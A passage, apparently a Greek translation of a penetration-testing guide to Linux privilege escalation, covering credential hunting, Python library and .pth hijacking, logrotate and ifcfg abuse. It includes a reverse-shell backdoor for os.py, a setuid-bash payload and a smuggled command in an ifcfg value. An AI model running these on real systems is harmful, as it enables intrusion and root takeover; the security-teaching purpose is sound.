scripts ή αρχεία ρυθμίσεων μπορεί να περιέχουν κωδικό πρόσβασης· εξακριβώστε ότι τα διαπιστευτήρια εξακολουθούν να ισχύουν για λογαριασμό του host και ότι η ισχύουσα πολιτική `sudo` του επιτρέπει την εκτέλεση προνομιούχας εντολής, πριν το χαρακτηρίσετε ως τοπική κλιμάκωση προνομίων. Καταγράψτε τις διαδρομές και τα δικαιώματα χωρίς να αντιγράψετε, να αποκρυπτογραφήσετε ή να προσαρτήσετε είδωλα κατά την παθητική απαρίθμηση.

Όταν εξετάζετε ένα αναγνώσιμο αρχείο αρχειοθέτησης, καταγράψτε τα ονόματα των αρχείων που περιέχει πριν αποσυμπιέσετε οτιδήποτε: μπορεί να υπάρχουν κρυφά αρχεία authenticator, υλικό με κωδικούς ανάκτησης ή κλειδιά SSH, ακόμη και αν τα ενεργά αντίγραφά τους είναι προστατευμένα. Τα ονόματα αρχείων αποτελούν μόνο ένδειξη· επαληθεύστε ξεχωριστά το υλικό και τυχόν επαναχρησιμοποίησή του σε λογαριασμό.

Δώστε προτεραιότητα σε **αναγνώσιμα αρχεία αρχειοθέτησης που ανήκουν σε άλλον χρήστη** μέσα σε καταλόγους αντιγράφων ασφαλείας, ιδίως σε όσα ανήκουν στον root και σε όσα είναι προσβάσιμα μέσω συμμετοχής σε ομάδα. Ένα παλιό αρχείο αρχειοθέτησης μπορεί να περιέχει ένα μυστικό ρυθμίσεων ή αυθεντικοποίησης, ακόμη και όταν το ενεργό αντίγραφο είναι προστατευμένο. Για ένα τοπικό UI αντιγράφων ασφαλείας όπως το [Backrest](https://garethgeorge.github.io/backrest/), ελέγξτε με ποιον λογαριασμό εκτελείται στην πράξη η υπηρεσία και αν ένας χρήστης με χαμηλότερα προνόμια μπορεί να διαβάσει τις ρυθμίσεις της ή να αυθεντικοποιηθεί στο UI. Τα [hooks](https://garethgeorge.github.io/backrest/docs/hooks) και η [διεπαφή εντολών restic](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) μπορούν να λειτουργούν με τα δικαιώματα πρόσβασης σε αρχεία και εκτέλεσης εντολών του daemon· το γεγονός ότι η υπηρεσία ακούει μόνο στο loopback δεν καθορίζει από μόνο του τις επιπτώσεις. Το `passwordBcrypt` του Backrest είναι ένα bcrypt hash κωδικοποιημένο σε base64, σύμφωνα με τον [κώδικα αυθεντικοποίησής του](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go), και όχι κωδικός πρόσβασης σε απλό κείμενο. Επιβεβαιώστε την ταυτότητα της υπηρεσίας, ότι τα διαπιστευτήρια μπορούν να χρησιμοποιηθούν και ότι υπάρχει πρόσβαση στο σχετικό plan ή repository, πριν θεωρήσετε ότι ένα εκτεθειμένο αρχείο αρχειοθέτησης ή UI επιτρέπει την υπέρβαση ενός ορίου προνομίων.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>Γνωστά αρχεία που περιέχουν κωδικούς πρόσβασης

Διαβάστε τον κώδικα του [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS): αναζητά **διάφορα πιθανά αρχεία που θα μπορούσαν να περιέχουν κωδικούς πρόσβασης**.\
**Ένα άλλο ενδιαφέρον εργαλείο** που μπορείτε να χρησιμοποιήσετε γι’ αυτόν τον σκοπό είναι το [**LaZagne**](https://github.com/AlessandroZ/LaZagne), μια εφαρμογή ανοιχτού κώδικα που χρησιμοποιείται για την ανάκτηση πολλών κωδικών πρόσβασης αποθηκευμένων σε τοπικό υπολογιστή με Windows, Linux ή Mac.

Αν το `/etc/guacamole/guacamole.properties` είναι αναγνώσιμο, εξετάστε τις ρυθμίσεις σύνδεσης στη βάση δεδομένων `mysql-*`, `postgresql-*` ή `sqlserver-*`. Εφόσον ο λογαριασμός έχει άδεια ανάγνωσης των πινάκων Guacamole JDBC, το `guacamole_connection_parameter` ενδέχεται να περιέχει αποθηκευμένες τιμές SSH για `username`, `password`, `private-key` ή `passphrase`. Ξεκινήστε από τα ID των συνδέσεων και τα ονόματα των παραμέτρων και, στη συνέχεια, εξετάστε μόνο τις σχετικές εγγραφές· μια αποθηκευμένη τιμή μπορεί να είναι δυναμικό token ή αναφορά σε vault, αντί για επαναχρησιμοποιήσιμο μυστικό. Δείτε το [σχήμα Guacamole JDBC](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) και τις [παραμέτρους σύνδεσης SSH](https://guacamole.apache.org/doc/gug/configuring-guacamole.html).

Ο [διαχειριστής κωδικών πρόσβασης pswm](https://github.com/Julynx/pswm#usage) αποθηκεύει από προεπιλογή ένα κρυπτογραφημένο vault στο `~/.local/share/pswm/pswm`. Αν το vault άλλου χρήστη είναι ορατό, ελέγξτε σε ποιον ανήκει και αν ο λογαριασμός σας μπορεί πράγματι να το διαβάσει. Η διαδρομή του vault από μόνη της δεν αποκαλύπτει διαπιστευτήρια· η ανάκτηση του κύριου κωδικού πρόσβασής του, ο εντοπισμός ενός επαναχρησιμοποιήσιμου κωδικού πρόσβασης λογαριασμού και η επιβεβαίωση των προνομίων αυτού του λογαριασμού είναι ξεχωριστά βήματα.

Η [προεπιλεγμένη βάση δεδομένων του Passpie](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) είναι το `~/.passpie/`, με ένα keyring `.keys` και κρυπτογραφημένα αρχεία διαπιστευτηρίων `.pass` σε καταλόγους ομάδων. Ένας ορατός κατάλογος βάσης δεδομένων αποτελεί μόνο ένδειξη διαδρομής: επιβεβαιώστε ότι υπάρχει πρόσβαση στο κλειδί και στη σχετική κρυπτογραφημένη εγγραφή, αν απαιτείται κύρια συνθηματική φράση και αν τα διαπιστευτήρια που ανακτήθηκαν ανήκουν σε λογαριασμό με περισσότερα προνόμια. Το Passpie υποστηρίζει επίσης [προσαρμοσμένες διαδρομές βάσης δεδομένων](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases), επομένως η προεπιλεγμένη διαδρομή δεν καλύπτει όλες τις περιπτώσεις. Η αυτοματοποιημένη απαρίθμηση θα πρέπει να παραθέτει μεταδεδομένα χωρίς να εξάγει διαπιστευτήρια ή να εμφανίζει υλικό κλειδιών.

### <span class="translation-source-anchor" id="logs"></span>Αρχεία καταγραφής

Αν μπορείτε να διαβάσετε αρχεία καταγραφής, ίσως βρείτε **ενδιαφέρουσες/εμπιστευτικές πληροφορίες μέσα σε αυτά**. Όσο πιο παράξενο είναι ένα αρχείο καταγραφής, τόσο πιο ενδιαφέρον θα είναι (πιθανότατα).\
Επίσης, ορισμένα "**κακώς**" ρυθμισμένα (με backdoor;) **αρχεία καταγραφής ελέγχου** ενδέχεται να σας επιτρέπουν να **καταγράφετε κωδικούς πρόσβασης** μέσα σε αυτά, όπως εξηγείται σε αυτή την ανάρτηση: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

Για να **διαβάσετε τα logs, η ομάδα** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) θα είναι πολύ χρήσιμη.

### <span class="translation-source-anchor" id="shell-files"></span>Αρχεία shell

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>Γενική αναζήτηση διαπιστευτηρίων/regex

Θα πρέπει επίσης να ελέγξετε για αρχεία που περιέχουν τη λέξη "**password**" στο **όνομά** τους ή μέσα στο **περιεχόμενό** τους, καθώς και για IP και διευθύνσεις email μέσα σε logs ή για μοτίβα regex που εντοπίζουν hashes.\
Δεν θα παραθέσω εδώ πώς γίνονται όλα αυτά, αλλά, αν σας ενδιαφέρει, μπορείτε να δείτε τους τελευταίους ελέγχους που εκτελεί το [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh).

## <span class="translation-source-anchor" id="writable-files"></span>Εγγράψιμα αρχεία

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Κατάληψη βιβλιοθήκης Python

Αν γνωρίζετε **από πού** πρόκειται να εκτελεστεί ένα Python script και **μπορείτε να γράψετε μέσα** σε αυτόν τον φάκελο ή μπορείτε να **τροποποιήσετε βιβλιοθήκες Python**, μπορείτε να τροποποιήσετε τη βιβλιοθήκη του λειτουργικού συστήματος και να προσθέσετε σε αυτήν ένα backdoor (αν μπορείτε να γράψετε εκεί όπου πρόκειται να εκτελεστεί το Python script, αντιγράψτε και επικολλήστε τη βιβλιοθήκη os.py).

Για να **προσθέσετε backdoor στη βιβλιοθήκη**, απλώς προσθέστε στο τέλος της βιβλιοθήκης os.py την ακόλουθη γραμμή (αλλάξτε τα IP και PORT):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="εγγράψιμο-pth-που-επεξεργάζεται-το-siteaddsitedir"></span><span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>Εγγράψιμο αρχείο `.pth` που επεξεργάζεται η `site.addsitedir()`

Μην θεωρείτε τη `site.addsitedir(DIR)` ισοδύναμη με τη `sys.path.append(DIR)`. Επεξεργάζεται επίσης κάθε αρχείο `*.pth` στον κατάλογο `DIR`. Μια γραμμή που αρχίζει με `import` ακολουθούμενο από κενό ή στηλοθέτη εκτελείται ως κώδικας Python. Αντίθετα, οι γραμμές που περιέχουν διαδρομές επιλύονται σε σχέση με τον κατάλογο site και προστίθενται μόνο όταν οι διαδρομές υπάρχουν.<sup>[[38]](#references)</sup>

Αυτό επιτρέπει την κλιμάκωση προνομίων όταν ένα πρόγραμμα Python που επιτρέπεται να εκτελεστεί μέσω sudo ή εκτελείται με άλλα αυξημένα προνόμια καλεί τη `site.addsitedir()` για έναν κατάλογο στον οποίο έχει δικαίωμα εγγραφής ο τρέχων χρήστης ή μία από τις ομάδες του. Ο κώδικας του `.pth` εκτελείται ενώ το προνομιούχο πρόγραμμα διαμορφώνει τη διαδρομή εισαγωγής του, πριν ξεκινήσει η κανονική του ενέργεια.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

Το εκτελέσιμο περιεχόμενο ενός αρχείου `.pth` πρέπει να χωρά σε μία γραμμή, αλλά τα ελληνικά ερωτηματικά δεν είναι κατάλληλα εδώ· οι άνω τελείες (semicolons) επιτρέπουν πολλές εντολές. Για παράδειγμα, μια διαδρομή εκτέλεσης ως root μπορεί να δημιουργήσει ένα αντίγραφο του Bash με setuid· εκτελέστε το Bash με `-p`, ώστε να διατηρήσει το effective ID του.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

Η επιλογή `-S` απενεργοποιεί μόνο την αυτόματη αρχικοποίηση του `site` από την Python. Δεν προστατεύει ένα πρόγραμμα που εισάγει ρητά το `site` και καλεί τη `site.addsitedir()`. Αφαιρέστε τους καταλόγους στους οποίους μπορεί να γράψει ένας επιτιθέμενος από τις διαδρομές εισαγωγής προνομιακών προγραμμάτων και απαιτήστε ο κατάλογος και τα αρχεία `.pth` που περιέχει να ανήκουν στον προνομιούχο διαχειριστή και να είναι εγγράψιμα μόνο από αυτόν.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="εκμετάλλευση-logrotate"></span><span class="translation-source-anchor" id="logrotate-exploitation"></span>Εκμετάλλευση του logrotate

Μια προνομιούχα εργασία `logrotate` μπορεί να δημιουργήσει μια διαδρομή εγγραφής αρχείων μεταξύ χρηστών όταν πράγματι περιστρέφει ένα log που βρίσκεται σε κατάλογο τον οποίο ένας χρήστης με λιγότερα προνόμια μπορεί να αντικαταστήσει ή να ανακατευθύνει κατά την περιστροφή. Ένα εγγράψιμο log από μόνο του αποτελεί απλώς ένδειξη προς διερεύνηση. Επιβεβαιώστε τον ακριβή ενεργό κανόνα και τις οδηγίες `create`, `olddir` και `su` που περιέχει· την πραγματική ταυτότητα με την οποία εκτελείται ο scheduler· τα δικαιώματα εγγραφής και αναζήτησης στον γονικό κατάλογο του log· και αν η εγκατεστημένη έκδοση και η πολιτική επιτρέπουν την αλλαγή προορισμού. Για να μετατραπεί η εγγραφή σε αρχείο εκκίνησης σε εκτέλεση εντολών, ένα προνομιούχο shell που θα εκτελεστεί αργότερα πρέπει επίσης να φορτώσει το αρχείο που προκύπτει. Εξετάστε το χρονοδιάγραμμα, τον κανόνα, την έκδοση/συσκευασία και τα μεταδεδομένα της διαδρομής χωρίς να ενεργοποιήσετε περιστροφή ή να επιχειρήσετε την εκμετάλλευση της συνθήκης ανταγωνισμού.

> [!TIP]
> Μην αντιμετωπίζετε την `3.18.0` ή οποιαδήποτε συμβολοσειρά έκδοσης από μόνη της ως όριο εκμεταλλευσιμότητας. Το [αρχείο αλλαγών του upstream](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) καταγράφει μέτρα θωράκισης για καταλόγους και symlinks σε πολλές εκδόσεις, ενώ οι διανομές ενδέχεται να μεταφέρουν διορθώσεις σε παλαιότερες εκδόσεις. Το [εγχειρίδιο του upstream](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) συνιστά τη χρήση του `su` όταν ο root περιστρέφει logs σε καταλόγους που ελέγχονται από μη προνομιούχους χρήστες· επαληθεύστε τον ενεργό κανόνα και την πραγματική συμπεριφορά.

Περισσότερες λεπτομέρειες σχετικά με την ευπάθεια θα βρείτε σε αυτή τη σελίδα: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

Μπορείτε να εκμεταλλευτείτε αυτή την ευπάθεια με το [**logrotten**](https://github.com/whotwagner/logrotten).

Αυτή η ευπάθεια μοιάζει πολύ με την [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(logs του nginx),** οπότε κάθε φορά που διαπιστώνετε ότι μπορείτε να τροποποιήσετε logs, ελέγξτε ποιος τα διαχειρίζεται και αν μπορείτε να κλιμακώσετε τα προνόμιά σας αντικαθιστώντας τα logs με symlinks.

### /etc/sysconfig/network-scripts/ (Centos/Redhat)

**Αναφορά ευπάθειας:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

Ένα αρχείο `ifcfg-*` αποτελεί ένδειξη προς διερεύνηση όταν ένας χρήστης με λιγότερα προνόμια μπορεί να το δημιουργήσει ή να το αλλάξει **και** μια προνομιούχα διαδικασία ενεργοποίησης δικτύου πρόκειται να διαβάσει το συγκεκριμένο αρχείο. Επιβεβαιώστε τα ισχύοντα δικαιώματα του αρχείου και του καταλόγου, την επιλεγμένη διεπαφή, την εγκατεστημένη υλοποίηση των `ifup`/`ifdown` και ποιος την καλεί. Ένα εγγράψιμο αρχείο από μόνο του δεν προκαλεί εκτέλεση. Ο [οδηγός δικτύωσης της Red Hat για το RHEL 7](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) διακρίνει τα παλαιού τύπου network scripts από το NetworkManager: το δεύτερο δεν ενεργοποιεί από μόνο του τα πρώτα. Η [τεκμηρίωση του RHEL 8](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) αναφέρει ότι τα προεπιλεγμένα `ifup`/`ifdown` χρησιμοποιούν το NetworkManager, ενώ το προαιρετικό πακέτο παλαιού τύπου παρέχει shell scripts.

Σε ένα σύστημα που χρησιμοποιεί πράγματι προνομιούχα scripts παλαιού τύπου, μια ανάθεση `ifcfg-*` όπως η `NAME=`, η οποία διαβάζεται από το shell ως πηγαίο περιεχόμενο και της οποίας η τιμή δεν περικλείεται σε εισαγωγικά, μπορεί να οδηγήσει σε εκτέλεση κώδικα. Επαληθεύστε τον ακριβή parser, την τιμή και τη διαδρομή ενεργοποίησης· μην συμπεραίνετε ότι γίνεται ερμηνεία από το shell μόνο από το όνομα του αρχείου ή από την παρουσία του NetworkManager. Ένα wrapper που επιτρέπεται μέσω sudo, γράφει δεδομένα του χρήστη που το καλεί σε ένα αρχείο `ifcfg-*` και στη συνέχεια καλεί το παλαιού τύπου `ifup`, αποτελεί ξεχωριστή διαδρομή προς αυτό το όριο, ακόμη και όταν ο χρήστης δεν μπορεί να επεξεργαστεί απευθείας το αρχείο.

Για παράδειγμα: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Σημειώστε το κενό διάστημα μεταξύ του Network και του /bin/id_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd και rc.d**

Ο κατάλογος `/etc/init.d` περιέχει **scripts** για το System V init (SysVinit), το **κλασικό σύστημα διαχείρισης υπηρεσιών του Linux**. Περιλαμβάνει scripts για την `start`, `stop`, `restart` και, μερικές φορές, `reload` υπηρεσιών. Αυτά μπορούν να εκτελεστούν απευθείας ή μέσω συμβολικών συνδέσμων που βρίσκονται στο `/etc/rc?.d/`. Μια εναλλακτική διαδρομή στα συστήματα Redhat είναι η `/etc/rc.d/init.d`.

Από την άλλη πλευρά, ο κατάλογος `/etc/init` συνδέεται με το **Upstart**, ένα νεότερο **σύστημα διαχείρισης υπηρεσιών** που εισήγαγε το Ubuntu και χρησιμοποιεί αρχεία ρυθμίσεων για εργασίες διαχείρισης υπηρεσιών. Παρά τη μετάβαση στο Upstart, τα scripts του SysVinit εξακολουθούν να χρησιμοποιούνται παράλληλα με τις ρυθμίσεις του Upstart, χάρη σε ένα επίπεδο συμβατότητας του Upstart.

Το **systemd** αναδεικνύεται ως ένα σύγχρονο σύστημα αρχικοποίησης και διαχείρισης υπηρεσιών, προσφέροντας προηγμένες δυνατότητες, όπως εκκίνηση daemons κατ’ απαίτηση, διαχείριση automount και στιγμιότυπα της κατάστασης του συστήματος. Οργανώνει τα αρχεία στο `/usr/lib/systemd/` για τα πακέτα της διανομής και στο `/etc/systemd/system/` για τις τροποποιήσεις του διαχειριστή, απλοποιώντας τη διαδικασία διαχείρισης του συστήματος.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="άλλα-κόλπα"></span><span class="translation-source-anchor" id="other-tricks"></span>Άλλα τεχνάσματα

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>Κλιμάκωση προνομίων μέσω NFS


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="διαφυγή-από-περιορισμένα-shell"></span><span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>Διαφυγή από περιορισμένα shells


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vmanage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="frameworks-rooting-android-κατάχρηση-manager-channel"></span><span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Frameworks rooting για Android: κατάχρηση του καναλιού του manager

Τα frameworks rooting για Android συνήθως κάνουν hook σε ένα syscall για να εκθέσουν προνομιούχες λειτουργίες του kernel σε έναν manager στο userspace. Η ανεπαρκής αυθεντικοποίηση του manager (π.χ. έλεγχοι υπογραφής που βασίζονται στη σειρά των FD ή ανεπαρκή συστήματα κωδικών πρόσβασης) μπορεί να επιτρέψει σε μια τοπική εφαρμογή να υποδυθεί τον manager και να αποκτήσει προνόμια root σε συσκευές που έχουν ήδη γίνει rooted. Μάθετε περισσότερα και δείτε λεπτομέρειες για την εκμετάλλευση εδώ:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="εντοπισμός-υπηρεσιών-vmware-tools-μέσω-regex-based-exec-για-lpe-cwe-426-cve-2025-41244"></span><span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>Τοπική κλιμάκωση προνομίων (CWE-426) μέσω ανακάλυψης υπηρεσιών του VMware Tools με exec βασισμένο σε regex (CVE-2025-41244)

Η ανακάλυψη υπηρεσιών στο VMware Tools/Aria Operations που καθοδηγείται από regex μπορεί να εξαγάγει τη διαδρομή ενός δυαδικού αρχείου από τις γραμμές εντολών διεργασιών και να το εκτελέσει με -v σε προνομιούχο περιβάλλον. Επιτρεπτικά μοτίβα (π.χ. με χρήση του \S) ενδέχεται να ταιριάξουν με listeners που έχει τοποθετήσει ένας επιτιθέμενος σε εγγράψιμες τοποθεσίες (π.χ. /tmp/httpd), οδηγώντας σε εκτέλεση ως root (CWE-426 Μη έμπιστη διαδρομή αναζήτησης).<sup>[[27]](#references)</sup>

Μάθετε περισσότερα και δείτε εδώ ένα γενικευμένο μοτίβο που εφαρμόζεται και σε άλλες υποδομές ανακάλυψης/παρακολούθησης:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="προστασίες-ασφάλειας-του-kernel"></span><span class="translation-source-anchor" id="kernel-security-protections"></span>Μηχανισμοί προστασίας του kernel

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>Περισσότερη βοήθεια

[Στατικά δυαδικά αρχεία impacket](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="εργαλεία-privesc-για-linuxunix"></span><span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Εργαλεία κλιμάκωσης προνομίων για Linux/Unix

### <span class="translation-source-anchor" id="καλύτερο-εργαλείο-για-την-αναζήτηση-διανυσμάτων-τοπικής-κλιμάκωσης-προνομίων-linux-linpeas"></span><span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Το καλύτερο εργαλείο για την αναζήτηση τρόπων τοπικής κλιμάκωσης προνομίων στο Linux:** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**: [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)(επιλογή -t)\
**Enumy**: [https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**Unix Privesc Check:** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**Linux Priv Checker:** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot:** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop:** Εντοπίζει ευπάθειες του kernel σε Linux και MAC [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**Mestaploit:** _**multi/recon/local_exploit_suggester**_\
**Linux Exploit Suggester:** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail (φυσική πρόσβαση):** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**Συλλογή περισσότερων scripts**: [https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [0xdf – HTB Planning (κλιμάκωση προνομίων μέσω του UI του Crontab, επαναχρησιμοποίηση διαπιστευτηρίων zip -P)](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era: πλαστογραφημένο payload .text_sig για monitor που εκτελείται μέσω cron](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Holiday Hack Challenge 2025: Παράκαμψη του Neighborhood Watch (παραβίαση μέσω του PATH με sudo env_keep)](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [Βασική κλιμάκωση προνομίων στο Linux](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [Οδηγός κλιμάκωσης προνομίων στο Linux](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [Επίθεση και άμυνα: Τεχνικές κλιμάκωσης προνομίων στο Linux το 2016](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [Κανείς δεν περιμένει εκτέλεση εντολών!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo (LD_PRELOAD) (κλιμάκωση προνομίων στο Linux)](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – Αναλυτική παρουσίαση των εργαστηριακών ασκήσεων - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation: Συμβουλές και τεχνάσματα για κλιμάκωση προνομίων στο Linux](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i: Εργαλείο απαρίθμησης και κλιμάκωσης προνομίων στο Linux](https://github.com/rtcrowley/linux-private-i)
- [14] [Τι είναι ένα socket;](https://www.linux.com/news/what-socket/)
- [15] [Αναλυτική παρουσίαση του Peppo (Proving Grounds)](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [Συνδεθείτε στο D-BUS](https://www.linuxjournal.com/article/7744)
- [17] [Κλιμάκωση προνομίων στο Linux μέσω εκτελέσιμων αρχείων SUID](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo Μέρος 2 – Κλιμάκωση προνομίων στο Linux](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [Πώς να διαχειρίζεστε ACL στο Linux](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [Απόκτηση πρόσβασης root σε Redhat/CentOS μέσω network-scripts](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [Τι είναι το systemd;](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka (εισαγωγή εντολών μέσω αριθμητικών εκφράσεων του bash στα logs, συνολική αλυσίδα)](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [Εγχειρίδιο GNU Bash – BASH_ENV (αρχείο εκκίνησης για μη διαδραστική λειτουργία)](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – HTB Environment (sudo env_keep BASH_ENV → root)](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous (κλιμάκωση προνομίων μέσω sudo terraform dev_overrides + συμβολικού συνδέσμου TF_VAR)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik (αντιγραφή μέσω cron με pg_basebackup → SUID bash)](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – Εσείς το ονομάζετε, το VMware του δίνει αυξημένα προνόμια (CVE-2025-41244)](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463: Κλιμάκωση προνομίων μέσω Sudo Chroot](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – Ευπάθειες κλιμάκωσης προνομίων στο Sudo CVE-2025-32462 και CVE-2025-32463](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB: Browsed](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – Κατάλογοι αποθετηρίου PYC](https://peps.python.org/pep-3147/)
